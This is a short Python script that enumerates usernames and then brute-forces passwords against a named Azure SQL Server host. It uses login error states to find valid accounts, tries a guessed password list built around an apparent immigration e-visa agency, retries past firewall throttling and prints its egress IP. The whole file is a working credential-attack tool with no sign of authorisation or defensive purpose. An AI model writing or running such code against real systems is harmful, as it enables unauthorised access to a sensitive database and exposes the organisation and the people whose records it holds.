import pymssql, re, time, sys, urllib.request
host = "svdbdevops02.database.windows.net"
try: print("egress IP:", urllib.request.urlopen("https://ifconfig.me",timeout=6).read().decode().strip())
except Exception: pass
SENT = "Zzz_NoSuch_1!"
UIDS = ["guest","sa","admin","sqladmin","azureadmin","svdbadmin","svdbdevops02",
        "svdbdevops02admin","devops","devopsadmin","dba","dbadmin","icsadmin",
        "icsdba","serveradmin","cloudadmin","adminuser","pipeline","mssql","root",
        "evisa","evisaadmin","ics","immigration"]
PWDS = ["","admin","Admin@123","Password","P@ssw0rd","P@ssw0rd123","Welcome@123",
        "ICS@123","ICS@1234","ICS@2024","Evisa@123","Evisa@1234","Devops@123",
        "Azure@123","Sql@123","Svdb@123","Prod@123","Visa@123","123456","Aa123456"]
def probe(uid,pwd,db="master"):
    for i in range(6):
        try:
            pymssql.connect(server=host,port=1433,user=uid,password=pwd,database=db,
                            login_timeout=10,timeout=10,encryption="require").close(); return "OK"
        except Exception as e:
            m=str(e)
            if "40615" in m: print("  firewall retry",uid,pwd); time.sleep(2+i); continue
            st=re.search(r'state\s*(\d+)',m,re.I)
            return f"state{st.group(1)}" if st else ("18456" if "18456" in m else m[:90])
    return "FIREWALL"
print("== enumerate ==")
exists=[]
for uid in UIDS:
    r=probe(uid,SENT); print(f"{uid:<18}-> {r}")
    if r in ("state8","OK"): exists.append(uid)
print("\n== brute ==")
hit=None
for uid in exists:
    for pwd in PWDS:
        r=probe(uid,pwd); print(f"{uid:<18}/{pwd!r:<16}-> {r}")
        if r=="OK": hit=(uid,pwd); break
    if hit: break
print("RESULT:",hit)
